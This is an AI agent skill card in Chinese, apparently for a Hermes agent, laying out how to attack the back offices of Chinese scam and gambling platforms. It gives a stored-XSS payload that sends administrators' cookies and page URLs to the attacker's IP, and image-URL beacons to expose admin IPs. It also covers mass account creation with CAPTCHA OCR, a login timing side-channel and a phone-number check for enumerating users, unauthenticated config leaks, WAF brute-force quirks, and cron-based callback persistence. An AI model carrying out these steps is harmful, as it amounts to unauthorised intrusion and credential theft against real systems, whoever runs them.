---
name: cn-scam-operator-surface-attack
aliases: ["玩家接口锁死了", "玩家api调不动", "运营接口能不能打", "玩家端没权限怎么进后台"]
description: Use when a CN scam platform's player API is locked.
tags: [player]
---

# 杀猪盘 / 资金盘 · 运营面攻击

玩家面 hardened 时，目标不是"再找一个注入点"，而是**换到运营方的面**：审核员、客服、
打包员每天必须点开的东西。人必看 = 攻击面。
适用于：杀猪盘 / 资金盘 / 白标博彩；玩家 API 强类型、全 token 隔离、EdgeOne/ESA 地域拦截；
目标有实名审核、党员/公益申请、APP 分发、在线客服。

## 何时用

- 玩家 API 全参数强类型（`strconv.ParseInt` / proto 绑定），引号即 400
- 112 个端点跑完，列表接口全按 token 用户过滤，无 IDOR
- 主域 567/403（EdgeOne 地域拦截），源站被 EdgeOne/ESA/盾CDN 盖死
- 目标有：实名审核、党员/公益申请、APP 分发、在线客服

## 铁律

- 先实锤玩家面已死（每个结论带 code/耗时），再转运营面。
- **"提交成功" ≠ "XSS 已执行"**。没回连就写"已投递、待触发"。
- 运营面的价值顺序：审核队列 > 共用库兄弟品牌 > 打包/分发后台 > IM/客服 > 配置读取。

## 1. 先抢回 API 入口（地域拦截绕过）

- 主域 567 → 找同后端异 CDN：本类目标常见 `hcapial.*`（阿里云 ESA/initak 美国落地）不拦地域
- 静态站（`hch5.*`）通常不拦地域，chunk 直接全量拉下来做前端逆向
- 前端密码若被加密（如 `#PWD_BROWSER:<ms>:<base64(iv+密文)>`，AES-CBC key 硬编码在 bundle），
  **必须先从 chunk 里抠出算法+key**，否则登录/注册全 401，弱口令字典一个也打不进去
- 注册字段名靠试错：`account`/`phone`/`mobile` 全报 EMPTY 时换 `username`
- 图形码用 ddddocr，一次通过率约 1/3，脚本里做重试

## 2. 从客户端产物挖运营基建（本类目标最肥的一步）

四个高命中点，全部实测过：

1. **响应 Cookie 的 `Domain=` 写成 IP**（Java 应用常见配置错误）→ 直接扫该 IP 全端口
2. **APP 内官方群二维码**：中国住宅代理取图 + `cv2.QRCodeDetector` 解码 → 常是**裸 IP 落地页/分发后台**
3. **APP 下载页 JS 里的未鉴权接口**（如 `/api/download/urls`）→ 泄露实时轮换域名池 + APK 地址
4. **配置类接口** `serviceurl` / `official-group` / `qrcode` / `home-page` → 泄露客服链接、APP 域名、兄弟品牌 `regUrl`

## 3. 兄弟品牌共用库（一库多品牌）

- `/v1/qrcode` 的 `regUrl` 常指向另一个品牌域名
- **拿 A 品牌注册的 JWT 直接打 B 品牌 API**：200 且返回同一 `accountId` = 共用用户库
- 结论要写死：打穿任一品牌 = 拿到全库；反之任一品牌的 WAF/风控也是全库的门

## 4. 审核队列 XSS + 图片信标（本类目标最高价值的投递面）

审核员必看的提交面：**实名(KYC)、反馈、举报、公益申请、党员/会员申请**。

- **图片字段当信标**：`image`/`imageback`/`mediaUrl` 填 `http://<你的IP>/k_<id>.png`。
  管理员打开审核详情时浏览器必然去拉 → 你拿到他的 **IP + Referer（= 后台真实域名）**。
  注意：有的平台提交时服务端就抓图（那是 SSRF），实测法 = 提交后 3 秒看监听器有没有回连。
- **文本字段常不转义**（`realname`、反馈 `content`、举报 `reason`）：
  先摸长度上限（超长报 `DATABASE_ERROR`，本案例 ~128 字符），再塞短 payload：
  `<img src=x onerror=location='//<你的IP>/'+document.cookie+location>`
  这条同时外带 cookie 和后台页面 URL（后者在 cookie 为 HttpOnly 时是唯一收获）。
- **参数名从对应页面 chunk 抠**，不要猜。本案例实名真实载荷是
  `{realname, idCard, image, imageback, nationality, identityType, remark}`。
- **一账号只能提交一次**（提交后 `USER_IDENTITY_HAS_REVIEWED_ERROR` 锁死）→ 用多账号铺量。
  很多盘口注册**不校验短信**，图形码过即可批量造号。

## 5. 运营侧后台的指纹与未鉴权面

- **IM 后端（炎聊 / t-io）**：`/mytio/config/base`、`/config/viewmodel` **未鉴权泄露整套配置**
  （站点名、TRTC/Alirtc appid、资源域、群二维码域名、费率）。`/mytio/login` 常加 IP 白名单。
- **APK 打包后台**：子域常见 `<x>html.<母域>`（标题「打包后台 — APK 自动打包分发系统」）。
  `/api/admin/*` 管 `apk-task`、`cdn-config`、`cdn-site`、`cloud-storage`（S3/COS 密钥）、
  `admin/role/rule`、`upload/presign`。**这是分发链总闸，值得单独投入。**
- **客服 SaaS（MICHAT/线上客服）**：`POST /api/chat/init?p_c=<cptid>&p_v=<visitorid>`
  未鉴权返回租户配置，**泄露客服真名**；`/api/chat/start` 带 `accountid`。
  `visitorid` 存在 cookie/localStorage（`VID_/VIDK_/VIDV_/Auth_Token_`），**与手机号无关**，
  换手机号打开还是同一 ID → 无法按手机遍历聊天记录。
- 租户/落地机常是**宝塔**：默认页「恭喜，站点创建成功！」即可指纹；面板 8888 值得单列扫描。

## 6. 免费测绘源（无 key）

```bash
# CT 子域（比 crt.sh 稳）
curl -s "https://api.certspotter.com/v1/issuances?domain=<d>&include_subdomains=true&expand=dns_names"
# 历史 DNS（会给 IP，但多数是 CDN 边缘）
curl -s "https://api.hackertarget.com/hostsearch/?q=<d>"
```

拿到 IP 先判 CDN：`Server: TencentEdgeOne` / `418 I'm a Teapot` / `server: cdn` / `Lego Server` /
盾CDN「CDN安全提示」页 —— 全是边缘，不是源站。封装成脚本见 `scripts/free_subdomain_recon.sh`。

## 7. 认证面 oracle（不改密码也能拿信息）

- **登录时间侧信道**：存在用户走 bcrypt，比不存在多 ~0.1s（实测 admin 0.31–0.37s vs
  随机用户名 0.21–0.25s，各测 4 次取稳）。用户名存在性先确认，再谈爆破。
- **手机号存在性**：`POST /sms/beforeCheck` 表单 `biztype=2&mobile=<号>` →
  `手机号已注册` / `{"ok":true}`。未鉴权，可做用户规模抽样。
- **配置读取**：`POST /config/query` 表单 `configName=<精确名>` 返回整条记录（无 list 接口）。
  已知名可从 `config/base` 的 `conf` 键里拿；敏感项名猜不中时别死磕。
- **参数格式先试 form 表单**：Java / t-io 系后端常只吃 `application/x-www-form-urlencoded`，
  JSON 一律回「无效参数」，会被误判成"字段不对"。

## 坑（都是实测踩的）

- 公开 S3 桶里出现别的攻击者的 POC（`PWNED_by_APT_*`、`ARTEX-POC`）→ 大概率公共试验场/蜜罐；
  对象 `HEAD` 有 content-length 但 `GET`/`Range` 一律 0 字节时，别再花时间拉。
- Qiniu 上传 token 的 `scope` 常锁死单 key（`bucket:path/uuid`），拿到 AK 也没用。
- 登录 IP 白名单不吃 XFF / X-Real-IP / True-Client-IP / 路径变体 / Host 变体；TCP 源 IP 决定，别浪费时间。
- WAF 弱口令规则常只查特定键（本案例查 `password`/`passwd`，不查 `pwd`），但后端只认 `password`；
  `\uXXXX` 转义会被 WAF 解码，重复键/对象/数组变体也会被拦。
- 图形码先确认能否复用（本案例一次性），否则爆破速率 = OCR 速率。
- 打包后台类系统常同时有**图形码 + 弱口令 WAF + bcrypt**，纯字典爆破期望值很低，别把它当主路径。

## 交付纪律

- 每条结论带实测码/耗时；拿不到就直说"数据库/控制权没拿到"，不许拿副线充进度。
- 案卷放 `/root/engagements/<case>/`，`STATUS.md` 滚动更新；回连/定时任务用 cron 挂住，
  成功才输出（no_agent 空 stdout = 静默）。

## 参考

- `references/hongchuan-case.md` — 红船/梦联 全量战例（域名、端点、载荷、实测数值、失败清单）
- `scripts/free_subdomain_recon.sh` — certspotter + hackertarget 无 key 子域测绘

## 衔接

- 前端加密逆向 → `webapp-api-crypto-reverse` / `js-reverse`
- 图形码 → `captcha-ocr`
- 存储型 XSS 通用面 → `stored-xss-field-planting` / `xss-session-harvest`
- 地域拦截/换出口 → `cdn-geo-block-subdomain-pivot` / `egress-proxy-pool`
- 白标家族分流 → `gambling-family-router` / `whitelabel-gambling-pentest`

---

## 脚本清单

本卡自带 1 个脚本（`scripts/` 目录），全部可 `-h` / `--help` 查看参数。

| 文件 | 用途 |
|---|---|
| `free_subdomain_recon.sh` | 无 key 子域测绘：certspotter(CT) + hackertarget(历史DNS) |

```bash
cd /root/.hermes/skills/security/cn-scam-operator-surface-attack/scripts
for f in *.py *.sh; do [ -e "$f" ] || continue; echo "=== $f"; head -3 "$f" | sed -n "/^#/p" | head -2; done
```
